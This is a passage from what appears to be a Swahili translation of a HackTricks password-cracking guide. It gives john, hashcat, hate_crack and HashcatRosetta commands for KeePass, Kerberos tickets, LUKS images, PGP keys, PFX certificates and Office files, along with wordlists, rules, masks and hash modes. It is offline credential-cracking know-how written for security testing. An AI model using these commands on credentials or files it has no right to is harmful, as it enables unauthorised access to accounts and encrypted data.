sudo apt-get install -y kpcli #Install keepass tools like keepass2john
keepass2john file.kdbx > hash #The keepass is only using password
keepass2john -k <file-password> file.kdbx > hash # The keepass is also using a file as a needed credential
#The keepass can use a password and/or a file as credentials, if it is using both you need to provide them to keepass2john
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

### Keberoasting

```bash
john --format=krb5tgs --wordlist=passwords_kerb.txt hashes.kerberoast
hashcat -m 13100 --force -a 0 hashes.kerberoast passwords_kerb.txt
./tgsrepcrack.py wordlist.txt 1-MSSQLSvc~sql01.medin.local~1433-MYDOMAIN.LOCAL.kirbi
```

### <span class="translation-source-anchor" id="lucks-image"></span>Picha ya Lucks

#### <span class="translation-source-anchor" id="mbinu-1"></span><span class="translation-source-anchor" id="method-1"></span>Mbinu ya 1

Sakinisha: [https://github.com/glv2/bruteforce-luks](https://github.com/glv2/bruteforce-luks)

```bash
bruteforce-luks -f ./list.txt ./backup.img
cryptsetup luksOpen backup.img mylucksopen
ls /dev/mapper/ #You should find here the image mylucksopen
mount /dev/mapper/mylucksopen /mnt
```

#### <span class="translation-source-anchor" id="mbinu-ya-2"></span><span class="translation-source-anchor" id="method-2"></span>Mbinu 2

```bash
cryptsetup luksDump backup.img #Check that the payload offset is set to 4096
dd if=backup.img of=luckshash bs=512 count=4097 #Payload offset +1
hashcat -m 14600 -a 0 luckshash  wordlists/rockyou.txt
cryptsetup luksOpen backup.img mylucksopen
ls /dev/mapper/ #You should find here the image mylucksopen
mount /dev/mapper/mylucksopen /mnt
```

Mafunzo mengine ya Luks BF: [http://blog.dclabs.com.br/2020/03/bruteforcing-linux-disk-encription-luks.html?m=1](http://blog.dclabs.com.br/2020/03/bruteforcing-linux-disk-encription-luks.html?m=1)

### Mysql

```bash
#John hash format
<USERNAME>:$mysqlna$<CHALLENGE>*<RESPONSE>
dbuser:$mysqlna$112233445566778899aabbccddeeff1122334455*73def07da6fba5dcc1b19c918dbd998e0d1f3f9d
```

### <span class="translation-source-anchor" id="pgpgpg-private-key"></span>Ufunguo binafsi wa PGP/GPG

```bash
gpg2john private_pgp.key #This will generate the hash and save it in a file
john --wordlist=/usr/share/wordlists/rockyou.txt ./hash
```

### Cisco

<figure><img src="../images/image (663).png" alt=""><figcaption></figcaption></figure>

### <span class="translation-source-anchor" id="dpapi-master-key"></span>Ufunguo Mkuu wa DPAPI

Tumia [https://github.com/openwall/john/blob/bleeding-jumbo/run/DPAPImk2john.py](https://github.com/openwall/john/blob/bleeding-jumbo/run/DPAPImk2john.py) kisha john

### <span class="translation-source-anchor" id="open-office-safu-wima-iliyolindwa-kwa-nenosiri"></span><span class="translation-source-anchor" id="open-office-pwd-protected-column"></span>Safu Wima ya Open Office Iliyolindwa kwa Nenosiri

Ikiwa una faili ya xlsx yenye safu wima iliyolindwa kwa nenosiri, unaweza kuondoa ulinzi huo:

- **Ipandishe kwenye google drive** na nenosiri litaondolewa kiotomatiki
- Ili **kuondoa** ulinzi huo **mwenyewe**:

```bash
unzip file.xlsx
grep -R "sheetProtection" ./*
# Find something like: <sheetProtection algorithmName="SHA-512"
hashValue="hFq32ZstMEekuneGzHEfxeBZh3hnmO9nvv8qVHV8Ux+t+39/22E3pfr8aSuXISfrRV9UVfNEzidgv+Uvf8C5Tg" saltValue="U9oZfaVCkz5jWdhs9AA8nA" spinCount="100000" sheet="1" objects="1" scenarios="1"/>
# Remove that line and rezip the file
zip -r file.xls .
```

### <span class="translation-source-anchor" id="pfx-certificates"></span>Vyeti vya PFX

```bash
# From https://github.com/Ridter/p12tool
./p12tool crack -c staff.pfx -f /usr/share/wordlists/rockyou.txt
# From https://github.com/crackpkcs12/crackpkcs12
crackpkcs12 -d /usr/share/wordlists/rockyou.txt ./cert.pfx
```

## <span class="translation-source-anchor" id="tools"></span>Zana

**Mifano ya hash:** [https://openwall.info/wiki/john/sample-hashes](https://openwall.info/wiki/john/sample-hashes)

### Hash-identifier

```bash
hash-identifier
> <HASH>
```

### <span class="translation-source-anchor" id="wordlists-1"></span>Orodha za Maneno

- **Rockyou**
- [**Probable-Wordlists**](https://github.com/berzerk0/Probable-Wordlists)
- [**Kaonashi**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/wordlists)
- [**Seclists - Passwords**](https://github.com/danielmiessler/SecLists/tree/master/Passwords)

### <span class="translation-source-anchor" id="wordlist-generation-tools"></span>**Zana za Kutengeneza Orodha za Maneno**

- [**kwprocessor**](https://github.com/hashcat/kwprocessor)**:** Kizalishaji cha hali ya juu cha mifuatano ya vitufe vya kibodi chenye herufi za msingi, ramani ya vitufe na njia zinazoweza kusanidiwa.

```bash
kwp64.exe basechars\custom.base keymaps\uk.keymap routes\2-to-10-max-3-direction-changes.route -o D:\Tools\keywalk.txt
```

### <span class="translation-source-anchor" id="john-mutation"></span>Mabadiliko ya John

Soma _**/etc/john/john.conf**_ na usanidi faili hiyo

```bash
john --wordlist=words.txt --rules --stdout > w_mutated.txt
john --wordlist=words.txt --rules=all --stdout > w_mutated.txt #Apply all rules
```

### Hashcat

#### <span class="translation-source-anchor" id="hashcat-attacks"></span>Mashambulizi ya Hashcat

- **Shambulio la orodha ya maneno** (`-a 0`) kwa kutumia kanuni

**Hashcat** tayari inakuja na **folda yenye kanuni** lakini unaweza kupata [**kanuni nyingine zinazovutia hapa**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/rules).

```
hashcat.exe -a 0 -m 1000 C:\Temp\ntlm.txt .\rockyou.txt -r rules\best64.rule
```

#### <span class="translation-source-anchor" id="eleza-na-chambua-faili-za-rules"></span><span class="translation-source-anchor" id="explain-and-profile-rule-files"></span>Eleza na chambua faili za kanuni

Kanuni za Hashcat hutekeleza opcode kutoka kushoto kwenda kulia. Ni rahisi kuelewa mpangilio huu vibaya shughuli zinapofanyika katika nafasi ya sifuri: `^e ^h ^t` huongeza `e` mwanzoni, kisha `h`, halafu `t`, na hivyo hubadilisha `password` kuwa `thepassword`. Ubadilishaji wa herufi hulinganisha byte kwa kutofautisha herufi kubwa na ndogo, kwa hiyo kanuni kama `sa@` haina athari kwa `A` iliyoandikwa kwa herufi kubwa. Jaribu kanuni usizozifahamu kwa maneno msingi yanayowakilisha herufi ndogo, herufi kubwa, na mchanganyiko wa herufi kubwa na ndogo kabla ya kutumia muda wa GPU kuziendesha.<sup>[[6]](#references)[[9]](#references)</sup>

[HashcatRosetta](https://github.com/bandrel/HashcatRosetta) inaweza kuonyesha kila mteuliwa wa hatua ya kati na kutoa muhtasari wa mgawanyo wa opcode katika faili nzima ya kanuni. Idadi za opcode zilizohesabiwa bila kuendesha kanuni huonyesha kama faili hasa huongeza herufi mwishoni, huongeza herufi mwanzoni, hubadilisha herufi, au hupunguza urefu wa maandishi. Hazithibitishi kwamba kanuni itafichua nenosiri, lakini husaidia kuchagua mkusanyiko wa kanuni unaolingana na mifumo ya nywila iliyoonekana katika kundi lengwa.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
uv tool install git+https://github.com/bandrel/HashcatRosetta.git
hashcat-rosetta --explain '^e ^h ^t' --baseword password
hashcat-rosetta rules.rule --analyze-rules
```

#### <span class="translation-source-anchor" id="punguza-sheria-zinazojirudia-kwa-kutumia-debug-logs"></span><span class="translation-source-anchor" id="reduce-redundant-rules-with-debug-logs"></span>Punguza kanuni zinazojirudia kwa kutumia kumbukumbu za utatuzi

Hali ya utatuzi ya Hashcat hurekodi mabadiliko yanayofanywa na kanuni kando na matokeo ya kawaida ya hali na matokeo. Hali ya `4` huandika `baseword:rule:candidate`; hali ya `5` huongeza orodha ya maneno ya chanzo. Weka `--debug-file` kwa uwazi kila wakati. Vinginevyo, Hashcat hufungua `hashcat.debugfile` katika saraka yake ya wasifu, na kuelekeza upya stdout hunasa mtiririko wa konsoli badala ya rekodi hizi. Faili za utatuzi hufunguliwa katika hali ya kuongeza maudhui mwishoni, kwa hivyo ondoa au hamisha faili ya zamani kabla ya kipimo kipya na uilinde kwa sababu ina maneno msingi na maneno yanayojaribiwa katika maandishi wazi.<sup>[[7]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
rm -f debug.txt
hashcat -m 1000 -a 0 --debug-mode 5 --debug-file debug.txt \
  -r rules.rule hashes.txt wordlist.txt
hashcat-rosetta debug.txt --rules --metric candidates --top 25
hashcat-rosetta debug.txt --basewords --detail
hashcat-rosetta debug.txt --wordlists --detail
hashcat-rosetta debug.txt --export report.json --format json
```

Tumia `frequency` kupata sheria zinazotumika mara nyingi zaidi, `basewords` kupima idadi ya ingizo tofauti yaliyoshughulikiwa, na `candidates` kuhesabu matokeo tofauti. Kupanga watahiniwa kwa kipaumbele kwa kawaida ndiyo hatua bora ya kuanzia unapopunguza sheria, kwa sababu sheria inayotumika mara nyingi bado inaweza kufanya ingizo mengi yatoe watahiniwa wale wale. Nakili sheria zenye thamani kubwa zaidi kwenye faili ndogo, iendeshe tena dhidi ya hash zilizobaki, kisha linganisha ripoti za kila uendeshaji. Modi `5` pia huonyesha kama kila wordlist ya chanzo inachangia maneno ya msingi yenye manufaa; lazimisha uchanganuzi kwa `--debug-mode 4` au `--debug-mode 5` pale alama za nukta mbili katika data zinapofanya utambuzi wa kiotomatiki usiwe wazi.<sup>[[6]](#references)[[9]](#references)</sup>

- Shambulio la **kuunganisha wordlist**

Inawezekana **kuunganisha wordlist 2 kuwa 1** kwa kutumia hashcat.\
Ikiwa orodha ya 1 ilikuwa na neno **"hello"** na ya pili ilikuwa na mistari 2 yenye maneno **"world"** na **"earth"**, maneno `helloworld` na `helloearth` yatazalishwa.

```bash
# This will combine 2 wordlists
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt

# Same attack as before but adding chars in the newly generated words
# In the previous example this will generate:
## hello-world!
## hello-earth!
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt -j $- -k $!
```

#### <span class="translation-source-anchor" id="grammar-driven-combinator-attacks-mfano-wa-office-iliyosimbwa-kwa-njia-fiche"></span><span class="translation-source-anchor" id="grammar-driven-combinator-attacks-encrypted-office-example"></span>Mashambulizi ya michanganyiko yanayoongozwa na sarufi (mfano wa Office iliyosimbwa kwa njia fiche)

Nenosiri linaweza kuwa refu na kuwa na aina kadhaa za herufi, lakini bado likawa na **nafasi finyu ya utafutaji yenye matokeo** linapofuata muundo unaojulikana. Kwa hati ya Office iliyosimbwa kwa njia fiche na kupatikana wakati wa tathmini iliyoidhinishwa, `office2john.py` hutoa rekodi ya kuthibitisha nenosiri; hii huwezesha kujaribu makisio kwenye mfumo wa karibu bila kufungiwa akaunti mtandaoni, kupunguzwa kwa kasi ya majaribio, au MFA. Haiondoi usimbaji fiche wa hati.<sup>[[2]](#references)[[5]](#references)</sup>

Ondoa sehemu ya jina la faili ambayo John huweka mwanzoni ili Hashcat ipokee rekodi ya uthibitishaji pekee:<sup>[[2]](#references)</sup>

```bash
python3 /path/to/office2john.py secrets.xlsx | sed 's/^[^:]*://' > office.hash
head -c 40 office.hash; echo
```

Chagua `-m` kwa kutegemea kiambishi awali kilichotolewa badala ya kiendelezi cha faili. Hashcat huoanisha `$office$*2007*`, `$office$*2010*`, na `$office$*2013*` na modi `9400`, `9500`, na `9600`; rekodi za zamani za `$oldoffice$0/$1` na `$oldoffice$3/$4` hutumia modi `9700` na `9800`, mtawalia.<sup>[[3]](#references)</sup>

Ikiwa taarifa zilizopatikana kutokana na matumizi ya nywila zilezile tena, sera, vidokezo, au watu wanaomfahamu mtumiaji zinaonyesha muundo kama `<word><number><optional !><word>`, tengeneza kiambishi awali kinachoweza kuorodheshwa kivyake kama kamusi ya kushoto. Mfano huu hujaribu nambari `0` hadi `99`; badilisha masafa na mbinu za kubadilisha kwa kutegemea ushahidi kutoka kwenye tathmini.<sup>[[5]](#references)</sup>

```bash
while IFS= read -r word; do
  for number in $(seq 0 99); do
    printf '%s%s\n%s%s!\n' "$word" "$number" "$word" "$number"
  done
done < words.txt > wordsAndNumbers.txt
```

Modi ya mashambulizi ya Hashcat `1` huongeza kila mstari wa kamusi ya kulia kwenye kila mstari wa kamusi ya kushoto, kwa hivyo faili zenye mistari `L` na `R` huzalisha watahiniwa `L × R` kabla ya kutumia kanuni zozote. Amri ifuatayo ni mahsusi kwa rekodi ya zamani ya `$oldoffice$3/$4`; badilisha modi kwa miundo mingine ya Office.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

```bash
hashcat -m 9800 -a 1 office.hash wordsAndNumbers.txt english-88k-upper.txt
```

Mtindo huu wa uchakataji wa awali unatumika pia kwa fomati nyingine zinazoweza kuthibitishwa bila mtandao: orodhesha tu matumizi yanayowezekana ya herufi kubwa, tarehe, vitenganishi, tarakimu au alama za uakifishaji kwa sehemu moja, kisha uiunganishe na sehemu iliyobaki badala ya kujaribu kwa brute force urefu wote uliobainishwa.<sup>[[4]](#references)[[5]](#references)</sup>

- **Shambulio la mask** (`-a 3`)

```bash
# Mask attack with simple mask
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt ?u?l?l?l?l?l?l?l?d

hashcat --help #will show the charsets and are as follows
? | Charset
===+=========
l | abcdefghijklmnopqrstuvwxyz
u | ABCDEFGHIJKLMNOPQRSTUVWXYZ
d | 0123456789
h | 0123456789abcdef
H | 0123456789ABCDEF
s | !"#$%&'()*+,-./:;<=>?@[\]^_`{|}~
a | ?l?u?d?s
b | 0x00 - 0xff

# Mask attack declaring custom charset
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt -1 ?d?s ?u?l?l?l?l?l?l?l?1
## -1 ?d?s defines a custom charset (digits and specials).
## ?u?l?l?l?l?l?l?l?1 is the mask, where "?1" is the custom charset.

# Mask attack with variable password length
## Create a file called masks.hcmask with this content:
?d?s,?u?l?l?l?l?1
?d?s,?u?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?l?1
## Use it to crack the password
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt .\masks.hcmask
```

#### <span class="translation-source-anchor" id="validate-hcmask-files-before-a-run"></span>Thibitisha faili za `.hcmask` kabla ya kuendesha

Mstari wenye muundo usio sahihi unaweza kupotea miongoni mwa mask halali, kwa hiyo thibitisha faili nzima na keyspace yake inayokadiriwa kabla ya kuanzisha shambulio. HashcatRosetta huonyesha mstari wenye hitilafu na kurejesha hali isiyo sifuri ikiwa mask yoyote si halali, jambo linalofanya ukaguzi huu ufaae kwa script au CI.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
hashcat-rosetta masks.hcmask --verify-masks
```

Usisanifishe faili za mask kwa kutumia vichanganuzi vya jumla vya CSV au maandishi. Hashcat inatumia seti maalum za herufi `?1` hadi `?8`, inachukulia `#` kuwa maoni tu ikiwa ni byte ya kwanza, na huondoa mifuatano ya escape ya backslash kwa mpito mmoja kabla ya kufasiri tokeni za `?`. Kwa hiyo, nafasi tupu mwanzoni kabla ya `#` ni data ya mask, na kutumia escape kunaweza kubadilisha ikiwa mfuatano ni maandishi halisi au tokeni ya seti ya herufi.<sup>[[6]](#references)[[9]](#references)</sup>

- Orodha ya maneno + Mask (`-a 6`) / Mask + Orodha ya maneno (`-a 7`) attack

```bash
# Mask numbers will be appended to each word in the wordlist
hashcat.exe -a 6 -m 1000 C:\Temp\ntlm.txt \wordlist.txt ?d?d?d?d

# Mask numbers will be prepended to each word in the wordlist
hashcat.exe -a 7 -m 1000 C:\Temp\ntlm.txt ?d?d?d?d \wordlist.txt
```

#### <span class="translation-source-anchor" id="mizunguko-ya-hashcat-iliyofunzwa-kulenga-shabaha-kwa-kutumia-hate_crack"></span><span class="translation-source-anchor" id="target-trained-hashcat-passes-with-hate_crack"></span>Mizunguko ya Hashcat iliyofunzwa kwa lengwa kwa kutumia hate_crack

[hate_crack](https://github.com/trustedsec/hate_crack) huratibu mizunguko ya Hashcat kwenye kompyuta yako baada ya kuwa na faili la hash na kujua mode yake ya Hashcat. Hashcat yenyewe lazima isakinishwe kando. Nakili hazina pamoja na submodules, endesha `make`, kisha anza kikao shirikishi; mode ya mfano `1000` ni NTLM, si chaguo-msingi la matumizi yote. Nakala za hazina zilizopo zinahitaji `git submodule update --init --recursive` kabla ya kutumia chaguo za PCFG na PRINCE-LING.<sup>[[13]](#references)[[14]](#references)</sup>

```bash
git clone --recurse-submodules https://github.com/trustedsec/hate_crack.git
cd hate_crack
make
hate_crack hashes.txt 1000
```

**Jifunze sarufi kutokana na maandishi ya kawaida yaliyopatikana.** Endesha kwanza hatua ya kamusi/sheria, kisha funza `pcfg_cracker` kwa maandishi ya kawaida yanayohusiana na lengo. Weka `pcfgRuleset` katika `config.json` iwe mkusanyiko wa sheria uliofunzwa na uchague PCFG (menyu `20`) ili kutuma miundo inayowezekana kwa mtiririko hadi Hashcat, au PRINCE-LING (`21`) ili kuunda orodha ya msingi ya PRINCE inayoongozwa na sarufi. Weka mipaka kwa jenereta hizo mbili kwa kutumia `pcfgMaxCandidates` na `pcfgPrinceLingMaxCandidates`; hate_crack haikufunzikii sarufi. PCFG hujifunza uwezekano wa miundo kama vile neno la msingi likifuatiwa na tarakimu na alama, tofauti na sarufi isiyobadilika katika [mfano wa viunganishi](#grammar-driven-combinator-attacks-encrypted-office-example).<sup>[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
cd pcfg_cracker
python3 trainer.py -t ../target-plaintexts.txt -r TARGET
cd ..
# Set pcfgRuleset to TARGET in config.json, then select 20 or 21.
hate_crack hashes.txt 1000
```

**Baini kanuni kwa kufanya uchanganuzi wa kinyume kutoka kwenye nywila zinazojulikana.** Spoonman (menyu `22`) huchukua mkusanyiko wa maandishi wazi, ikiwemo faili ya `.out` ya kipindi cha sasa ikiwa si tupu, na hubaini maneno ya msingi yenye herufi ndogo pamoja na kanuni za Hashcat zinazoweza kuunda upya nywila zilizopatikana. Hupanga kanuni kulingana na idadi ya nywila za mkusanyiko zinazoweza kuundwa upya kwa kila kanuni. Anza na kundi la kanuni zinazofunika 50% ya juu, na upanue tu ikiwa ongezeko la idadi ya michanganyiko inayoweza kujaribiwa lina sababu ya msingi; changanya maneno ya msingi yaliyobainishwa na orodha nyingine husika za maneno pale ambapo mzizi wa neno uliokosekana, badala ya badiliko lake, ndio unaopunguza uwezo wa kufunika nywila. Hashcat hukubali upeo wa vitendakazi 31 kwa kila kanuni, na alfabeti yake ya nafasi hushughulikia fahirisi `0`–`35` pekee; Spoonman hutumia neno la msingi halisi na kanuni isiyofanya mabadiliko wakati nywila haiwezi kuwakilishwa kwa mfumo huo. Mikusanyiko mikubwa sana inaweza kufikia kikomo cha kihesabu chake chenye ukomo wa kumbukumbu, kwa hiyo soma kiwango cha kufunika kilichoripotiwa badala ya kudhani kuwa nywila zote zimeundwa upya. Angalia [jinsi kanuni za Hashcat zinavyofanya kazi](#explain-and-profile-rule-files) kabla ya kutumia tena matokeo hayo kivyake.<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

**Chagua zana ya kuzalisha kulingana na ushahidi uliopo.** OMEN (`13`) hufunza modeli ya mabadiliko kati ya herufi kwa kutumia orodha ya nywila na kuorodhesha nywila za kujaribu kwa mpangilio wa uwezekano, hadi kikomo kilichowekwa na `omenMaxCandidates`. Markov brute force (`15`) inaweza badala yake kuunda jedwali la `.hcstat2` kutoka kwenye nywila za `.out` zilizofumbuliwa kwa sasa au orodha iliyochaguliwa, kisha kujaribu mfululizo wa urefu unaoongezeka hatua kwa hatua. Wakati taarifa za lengo ni maandishi ya kawaida badala ya nywila, N-gram (`16`) huingiza mkusanyiko wa maandishi, ikiwemo ingizo la gzip, kwenye `ngramX.bin`; ukubwa wake chaguomsingi wa kundi ni tatu. Hizi ni njia mbadala, si nakala tatu za orodha ileile ya nywila za kujaribu.<sup>[[11]](#references)[[13]](#references)[[14]](#references)</sup>

**Panua tu makundi madogo yenye uwezekano wa kufaa.** Permutation (`17`) hupanga upya kila herufi katika kila neno la ingizo, hivyo hata neno moja lenye herufi nane hutoa mipangilio `8!`. Combipow (`19`) hutoa michanganyiko isiyo tupu ya sehemu za kundi dogo la maneno ya kirai cha nywila; `-s` huingiza nafasi, na zana hukataa ingizo lenye mistari zaidi ya 63. Combinator (`6`) inaweza kuunganisha orodha nyingi za maneno kwa vitenganishi kupitia `--sepFill`; uunganishaji wa kawaida wa orodha mbili tayari unashughulikiwa na [combinator ya asili ya Hashcat](#hashcat-attacks) iliyo hapo juu.<sup>[[13]](#references)[[14]](#references)</sup>

**Weka kikomo cha rasilimali kwa mashambulizi yanayotumia matokeo kama mrejesho.** Fingerprint (`5`) hupanua hatua kwa hatua nywila mpya zilizofumbuliwa kwa kutumia urefu wa vipande unaoongezeka, badala ya kupanua tena mkusanyiko mzima kila mzunguko; kizingiti chake cha idadi ya michanganyiko inayoweza kujaribiwa huruka jaribio la `-a 1` ikiwa ni kubwa kupita kiasi. Hybrid (`7`) hujaribu kwanza nyongeza za `?s?d` zinazohitaji rasilimali chache kabla ya kutumia mask pana zaidi za `?a` za kuongeza mwanzoni au mwishoni, huku `hcatHybridMaxRuntime` ikiweka kikomo cha uendeshaji. Hili ni muhimu kwa sababu gharama ya jaribio la hybrid ni ukubwa wa orodha ya maneno ukizidishwa kwa idadi ya michanganyiko ya mask, hivyo mask pana inayotumiwa dhidi ya orodha kubwa inaweza kuzidi kwa mbali gharama ya majaribio ya awali.<sup>[[13]](#references)[[14]](#references)</sup>

**Zalisha nywila za kujaribu kutoka kwenye nywila zilizopatikana kwa kutumia LLM ya ndani.** Baada ya jaribio la awali kutoa `<hashfile>.out` isiyo tupu, shambulizi la LLM la hate_crack (menyu kuu `12`, menyu ndogo ya **Nywila zilizofumbuliwa** `3`) linaweza kubaini maneno ya msingi, miaka, viambishi vya mwisho na matumizi ya herufi kubwa na ndogo vinavyohusiana na lengo, kisha kuwasilisha nywila mpya za kujaribu kwa Hashcat. Mikusanyiko midogo inaweza kujumuisha nywila za maandishi wazi zilizopatikana katika kidokezo kinachopelekwa kwa modeli; mikusanyiko mikubwa badala yake hufupishwa kuwa takwimu. Hii hutumia mifumo iliyobainika kuunda uwezekano mpya badala ya kurudia tu [kanuni](#explain-and-profile-rule-files) au [mask](#hashcat-attacks) zilizowekwa hapo juu.<sup>[[13]](#references)[[14]](#references)</sup>

Sanidi modeli ya ndani ya Ollama ambayo tayari inahudumiwa ndani ya `.env` ya hate_crack; haipakui modeli hiyo kiotomatiki. `OLLAMA_NO_CLOUD=true` hukataa modeli zenye alama ya cloud na anwani za endpoint zilizo nje ya eneo husika. Endpoint ya localhost pekee haitoshi: Ollama inaweza kupitisha maombi ya modeli ya `-cloud` kwa seva ya mbali, na vidokezo vinaweza kuwa na nywila za maandishi wazi zilizopatikana au takwimu za mkusanyiko. Mpangilio huu bado huruhusu endpoint za mtandao binafsi na hauwezi kuondoa uwezekano wa proxy ya usafirishaji wa data, kwa hiyo thibitisha njia inayotumiwa na modeli kutoa majibu kabla ya kutuma data ya mteja.<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

```dotenv
LLM_BACKEND=ollama
OLLAMA_HOST=localhost:11434
OLLAMA_MODEL=qwen3:4b-instruct
OLLAMA_NO_CLOUD=true
```

```bash
hate_crack hashes.txt 1000
# Select 12 (LLM Attack), then 3 (Cracked passwords).
```

Linganisha idadi ya maneno teule yanayozalishwa na majaribio ya gharama nafuu zaidi yanayotumia rule, mask, na modeli iliyofundishwa kwa shabaha kabla ya kutenga bajeti kubwa zaidi. Modeli huzalisha makisio; Hashcat bado huyajaribu dhidi ya hash.<sup>[[13]](#references)[[14]](#references)</sup>

#### <span class="translation-source-anchor" id="hashcat-modes"></span>Modi za Hashcat

```bash
hashcat --example-hashes | grep -B1 -A2 "NTLM"
```

Kuvunja Hash za Linux - faili la /etc/shadow

```
 500 | md5crypt $1$, MD5(Unix)                          | Operating-Systems
3200 | bcrypt $2*$, Blowfish(Unix)                      | Operating-Systems
7400 | sha256crypt $5$, SHA256(Unix)                    | Operating-Systems
1800 | sha512crypt $6$, SHA512(Unix)                    | Operating-Systems
```

Kuvunja Hash za Windows

```
3000 | LM                                               | Operating-Systems
1000 | NTLM                                             | Operating-Systems
```

Kuvunja Hashi za Programu Zinazotumika Sana

```
  900 | MD4                                              | Raw Hash
    0 | MD5                                              | Raw Hash
 5100 | Half MD5                                         | Raw Hash
  100 | SHA1                                             | Raw Hash
10800 | SHA-384                                          | Raw Hash
 1400 | SHA-256                                          | Raw Hash
 1700 | SHA-512                                          | Raw Hash
```



## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Ndani ya GoBruteforcer: mipangilio chaguomsingi ya seva iliyozalishwa na AI, nywila dhaifu, na kampeni zinazolenga sarafu za kidijitali](https://research.checkpoint.com/2026/inside-gobruteforcer-ai-generated-server-defaults-weak-passwords-and-crypto-focused-campaigns/)
- [2] [John the Ripper: `office2john.py`](https://github.com/openwall/john/blob/bleeding-jumbo/run/office2john.py)
- [3] [Hash za mfano za Hashcat na modi za Microsoft Office](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [4] [Shambulio la combinator la Hashcat](https://hashcat.net/wiki/doku.php?id=combinator_attack)
- [5] [Mipango ya urithi wa taarifa za uthibitishaji](https://pentestpartners.com/security-blog/estate-planning-of-credentials)
- [6] [Hazina ya HashcatRosetta](https://github.com/bandrel/HashcatRosetta)
- [7] [Utekelezaji wa debug-file wa Hashcat](https://github.com/hashcat/hashcat/blob/master/src/debugfile.c)
- [8] [Msaada wa mstari wa amri wa Hashcat](https://github.com/hashcat/hashcat/blob/master/docs/hashcat-help.md)
- [9] [HashcatRosetta: Kusoma Jiwe la Rosetta la Uvunjaji wa Nywila](https://trustedsec.com/blog/hashcatrosetta-reading-the-rosetta-stone-of-password-cracking)
- [10] [Hazina na matumizi ya PCFG Cracker](https://github.com/lakiw/pcfg_cracker)
- [11] [Hazina na mwongozo wa mtumiaji wa OMEN](https://github.com/RUB-SysSec/OMEN)
- [12] [Suala la awali la Spoonman na muundo wa kutengeneza kanuni](https://github.com/trustedsec/hate_crack/issues/169)
- [13] [Hazina ya hate_crack na nyaraka za mashambulio](https://github.com/trustedsec/hate_crack)
- [14] [Nini Kipya katika hate_crack Tangu 2.0](https://trustedsec.com/blog/whats-new-in-hate-crack-since-2-0)
- [15] [Sera ya marudio ya LLM ya hate_crack](https://github.com/trustedsec/hate_crack/blob/main/hate_crack/llm.py)
- [16] [Matumizi ya bkcrack](https://github.com/kimci86/bkcrack/blob/master/readme.md)
- [17] [Mafunzo ya bkcrack kuhusu maandishi ya wazi yanayojulikana](https://github.com/kimci86/bkcrack/blob/master/example/tutorial.md)
{{#include ../banners/hacktricks-training.md}}
